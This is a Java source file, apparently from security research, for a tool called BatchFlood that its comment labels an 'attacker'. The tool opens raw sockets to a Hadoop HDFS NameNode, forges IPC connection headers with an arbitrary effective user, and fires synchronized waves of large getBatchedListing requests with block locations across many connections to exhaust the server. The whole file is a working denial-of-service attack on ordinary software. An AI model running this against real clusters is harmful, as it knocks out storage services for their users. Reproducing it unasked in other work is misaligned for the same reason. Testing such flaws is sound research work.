import java.io.*;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.security.SecureRandom;
import java.util.*;
import java.util.concurrent.CyclicBarrier;
import java.util.concurrent.atomic.AtomicInteger;
import org.apache.hadoop.thirdparty.protobuf.ByteString;
import org.apache.hadoop.thirdparty.protobuf.CodedInputStream;
import org.apache.hadoop.thirdparty.protobuf.Message;
import org.apache.hadoop.ipc.protobuf.RpcHeaderProtos.*;
import org.apache.hadoop.ipc.protobuf.IpcConnectionContextProtos.*;
import org.apache.hadoop.ipc.protobuf.ProtobufRpcEngine2Protos.RequestHeaderProto;
import org.apache.hadoop.hdfs.protocol.proto.ClientNamenodeProtocolProtos.*;
import org.apache.hadoop.hdfs.protocol.proto.HdfsProtos.*;

/**
 * B30 attacker (B30 design §2.5; S1's BatchFlood with one change: --paths <file> sends the file's lines (one path per
 * line, e.g. the 100 distinct d/f00 ... d/f99) as the call's path list instead of --path repeated --m times).
 * S1 attacker (S1 design §2.5). Plain java.net.Socket; frames built with Hadoop's generated protobuf classes (as U6's
 * PipeList / B9's LocFlood). Effective user --user (default attacker), protocol ClientProtocol, method
 * getBatchedListing{paths = --path repeated --m times, startAfter = empty, needLocation = true}.
 * WAVE MODE: --c connections; each wave, every connection thread waits at a barrier, sends one call (all within a few ms),
 * then reads its whole response (4-byte length, RpcResponseHeaderProto, body discarded through a 1 MiB buffer) and records
 * it; the next wave starts when all c are back. A connection that fails reconnects (logged) before the next wave.
 *   --calls M (waves; 0 = until stop) | --duration S | --close-file F (stop when F exists)
 * The first SUCCESS response of the process is decoded while streaming (listings, entries, blocks per listing, hasMore),
 * without holding the whole body. One JSON line per call / event on stdout ("t" = epoch ms).
 */
public class BatchFlood {
  static PrintStream out = System.out;
  static synchronized void log(String ev, String kv) {
    out.println("{\"t\":" + System.currentTimeMillis() + ",\"ev\":\"" + ev + "\"" + (kv.isEmpty() ? "" : "," + kv) + "}");
    out.flush();
  }
  static byte[] frame(Message... msgs) throws IOException {
    ByteArrayOutputStream b = new ByteArrayOutputStream();
    for (Message m : msgs) m.writeDelimitedTo(b);
    byte[] body = b.toByteArray();
    ByteArrayOutputStream f = new ByteArrayOutputStream();
    new DataOutputStream(f).writeInt(body.length);
    f.write(body);
    return f.toByteArray();
  }
  static String esc(Object o) {
    String s = String.valueOf(o).replace('"', '\'').replace('\n', ' ').replace('\\', '/');
    return s.length() > 200 ? s.substring(0, 200) : s;
  }

  static String host, path, user, closeFile; static int port, m;
  static List<String> pathList = null;
  static volatile boolean stop = false;
  static final AtomicInteger decoded = new AtomicInteger();
  static final String proto = "org.apache.hadoop.hdfs.protocol.ClientProtocol";
  static CyclicBarrier barrier;
  static final AtomicInteger wave = new AtomicInteger(-1);

  public static void main(String[] a) throws Exception {
    Map<String, String> o = new HashMap<>();
    for (int i = 0; i < a.length; i++) o.put(a[i].substring(2), a[++i]);
    host = o.get("host"); port = Integer.parseInt(o.getOrDefault("port", "8020"));
    path = o.get("path"); user = o.getOrDefault("user", "attacker");
    m = Integer.parseInt(o.getOrDefault("m", "100"));
    if (o.containsKey("paths")) {
      pathList = new ArrayList<>();
      for (String l : java.nio.file.Files.readAllLines(java.nio.file.Paths.get(o.get("paths")))) if (!l.trim().isEmpty()) pathList.add(l.trim());
      m = pathList.size(); path = "@" + o.get("paths");
    }
    closeFile = o.getOrDefault("close-file", "");
    final int c = Integer.parseInt(o.getOrDefault("c", "1"));
    final long calls = Long.parseLong(o.getOrDefault("calls", "0"));
    long duration = Long.parseLong(o.getOrDefault("duration", "0"));
    barrier = new CyclicBarrier(c, () -> { int w = wave.incrementAndGet(); log("wave", "\"wave\":" + w); });
    log("start", "\"host\":\"" + host + "\",\"path\":\"" + path + "\",\"m\":" + m + ",\"c\":" + c + ",\"calls\":" + calls
        + ",\"duration\":" + duration + ",\"user\":\"" + user + "\"");
    Thread[] th = new Thread[c];
    for (int i = 0; i < c; i++) {
      final int id = i;
      th[i] = new Thread(() -> conn(id, calls), "conn-" + i);
      th[i].setDaemon(true); th[i].start();
    }
    long tStart = System.currentTimeMillis();
    long end = duration > 0 ? tStart + duration * 1000 : Long.MAX_VALUE;
    while (true) {
      boolean alive = false; for (Thread t : th) alive |= t.isAlive();
      if (!alive) { log("all_done", ""); break; }
      if (!closeFile.isEmpty() && new File(closeFile).exists()) { log("close_file_seen", ""); break; }
      if (System.currentTimeMillis() > end) { log("duration_end", ""); break; }
      Thread.sleep(200);
    }
    stop = true;
    log("end", "");
    System.exit(0);
  }

  /** InputStream view of exactly n bytes of the underlying stream. */
  static final class Lim extends InputStream {
    final InputStream in; long left;
    Lim(InputStream in, long n) { this.in = in; this.left = n; }
    public int read() throws IOException { if (left <= 0) return -1; int b = in.read(); if (b >= 0) left--; return b; }
    public int read(byte[] b, int off, int len) throws IOException {
      if (left <= 0) return -1;
      int r = in.read(b, off, (int) Math.min(len, left));
      if (r > 0) left -= r;
      return r;
    }
    void drain(byte[] buf) throws IOException {
      while (left > 0) { int r = read(buf, 0, buf.length); if (r < 0) throw new EOFException("mid-body, left " + left); }
    }
  }

  static void conn(int id, long calls) {
    long done = 0; int callId = 0;
    Socket s = null; OutputStream os = null; DataInputStream in = null; ByteString clientId = null;
    byte[] buf = new byte[1 << 20];
    List<String> paths = new ArrayList<>(m);
    if (pathList != null) paths.addAll(pathList); else for (int i = 0; i < m; i++) paths.add(path);
    while (!stop && (calls == 0 || done < calls)) {
      try {
        if (s == null) {
          byte[] cid = new byte[16]; new SecureRandom().nextBytes(cid);
          clientId = ByteString.copyFrom(cid);
          s = new Socket();
          s.connect(new InetSocketAddress(host, port), 10000);
          os = new BufferedOutputStream(s.getOutputStream(), 65536);
          in = new DataInputStream(new BufferedInputStream(s.getInputStream(), 1 << 20));
          os.write(new byte[] {'h', 'r', 'p', 'c', 9, 0, 0});
          os.write(frame(RpcRequestHeaderProto.newBuilder().setRpcKind(RpcKindProto.RPC_PROTOCOL_BUFFER)
                  .setRpcOp(RpcRequestHeaderProto.OperationProto.RPC_FINAL_PACKET).setCallId(-3).setClientId(clientId)
                  .setRetryCount(-1).build(),
              IpcConnectionContextProto.newBuilder().setProtocol(proto)
                  .setUserInfo(UserInformationProto.newBuilder().setEffectiveUser(user)).build()));
          os.flush();
          log("connected", "\"conn\":" + id + ",\"lport\":" + s.getLocalPort());
        }
        barrier.await();
        int w = wave.get();
        Message req = GetBatchedListingRequestProto.newBuilder().addAllPaths(paths).setStartAfter(ByteString.EMPTY)
            .setNeedLocation(true).build();
        RequestHeaderProto rh = RequestHeaderProto.newBuilder().setMethodName("getBatchedListing")
            .setDeclaringClassProtocolName(proto).setClientProtocolVersion(1).build();
        long t0 = System.currentTimeMillis();
        os.write(frame(RpcRequestHeaderProto.newBuilder().setRpcKind(RpcKindProto.RPC_PROTOCOL_BUFFER)
            .setRpcOp(RpcRequestHeaderProto.OperationProto.RPC_FINAL_PACKET).setCallId(callId++).setClientId(clientId)
            .setRetryCount(-1).build(), rh, req));
        os.flush();
        int len = in.readInt();
        long t1 = System.currentTimeMillis();
        Lim lim = new Lim(in, len & 0xffffffffL);
        RpcResponseHeaderProto h = RpcResponseHeaderProto.parseDelimitedFrom(lim);
        String dec = "";
        boolean ok = h.getStatus() == RpcResponseHeaderProto.RpcStatusProto.SUCCESS;
        if (ok && decoded.compareAndSet(0, 1)) dec = decode(lim);
        lim.drain(buf);
        long t2 = System.currentTimeMillis();
        String extra = "";
        if (!ok) extra = ",\"exc\":\"" + esc(h.getExceptionClassName()) + "\",\"msg\":\"" + esc(h.getErrorMsg()) + "\"";
        log("call", "\"conn\":" + id + ",\"wave\":" + w + ",\"t0\":" + t0 + ",\"first_byte_ms\":" + (t1 - t0)
            + ",\"ms\":" + (t2 - t0) + ",\"len\":" + ((len & 0xffffffffL) + 4) + ",\"status\":\"" + h.getStatus() + "\"" + extra);
        if (!dec.isEmpty()) log("decoded", dec);
        done++;
      } catch (Throwable e) {
        log("conn_error", "\"conn\":" + id + ",\"done\":" + done + ",\"err\":\"" + esc(e.getClass().getName() + ": " + e.getMessage()) + "\"");
        try { if (s != null) s.close(); } catch (IOException x) { }
        s = null;
        if (e instanceof InterruptedException || e instanceof java.util.concurrent.BrokenBarrierException) return;
        try { Thread.sleep(1000); } catch (InterruptedException ie) { return; }
      }
    }
    try { if (s != null) s.close(); } catch (IOException x) { }
  }

  /** Streams the GetBatchedListingResponseProto (varint length + message) without holding the whole body. */
  static String decode(InputStream lim) {
    try {
      CodedInputStream ci = CodedInputStream.newInstance(lim, 1 << 16);
      ci.setSizeLimit(Integer.MAX_VALUE);
      int msgLen = ci.readRawVarint32();
      int old = ci.pushLimit(msgLen);
      int listings = 0, entries = 0, exceptions = 0, minB = Integer.MAX_VALUE, maxB = 0, located = 0;
      long blocks = 0; boolean hasMore = false; int saLen = -1; long fileLen = -1; String dn = ""; long parentIdxSum = 0;
      while (true) {
        int tag = ci.readTag();
        if (tag == 0) break;
        int field = tag >>> 3;
        if (field == 1) {
          int l = ci.readRawVarint32();
          int o2 = ci.pushLimit(l);
          BatchedDirectoryListingProto p = BatchedDirectoryListingProto.parseFrom(ci);
          ci.popLimit(o2);
          listings++; parentIdxSum += p.getParentIdx();
          if (p.hasException()) exceptions++;
          for (HdfsFileStatusProto f : p.getPartialListingList()) {
            entries++;
            if (f.hasLocations()) {
              located++;
              int nb = f.getLocations().getBlocksCount();
              blocks += nb; minB = Math.min(minB, nb); maxB = Math.max(maxB, nb);
              fileLen = f.getLocations().getFileLength();
              if (dn.isEmpty() && nb > 0 && f.getLocations().getBlocks(0).getLocsCount() > 0)
                dn = f.getLocations().getBlocks(0).getLocs(0).getId().getHostName();
            }
          }
        } else if (field == 2) hasMore = ci.readBool();
        else if (field == 3) saLen = ci.readBytes().size();
        else ci.skipField(tag);
      }
      ci.popLimit(old);
      return "\"listings\":" + listings + ",\"entries\":" + entries + ",\"located\":" + located + ",\"exceptions\":" + exceptions
          + ",\"blocks_total\":" + blocks + ",\"blocks_min\":" + (located > 0 ? minB : 0) + ",\"blocks_max\":" + maxB
          + ",\"fileLength\":" + fileLen + ",\"hasMore\":" + hasMore + ",\"startAfter_len\":" + saLen
          + ",\"parentIdx_sum\":" + parentIdxSum + ",\"dn\":\"" + dn + "\",\"msg_len\":" + msgLen
          + ",\"serialized_per_block\":" + (blocks > 0 ? String.format("%.1f", (double) msgLen / blocks) : "0");
    } catch (Throwable e) {
      return "\"decode_error\":\"" + esc(e.getClass().getName() + ": " + e.getMessage()) + "\"";
    }
  }
}
